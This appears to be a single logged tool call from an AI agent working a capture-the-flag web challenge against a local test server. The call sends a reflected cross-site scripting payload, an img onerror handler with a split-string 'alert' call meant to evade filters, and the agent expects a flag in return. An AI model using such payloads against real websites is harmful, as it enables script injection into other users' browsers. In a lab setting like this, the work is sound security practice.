# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, server uses PhantomJS headless to execute reflected XSS; img onerror is well-supported in WebKit unlike svg onload which may fail; expect flag if alert is captured","directly_call_identifier":"test_img_onerror_payload_phantomjs","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"name=\u003cimg src=x onerror=window['al'+'ert']('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32861/page"}}
```

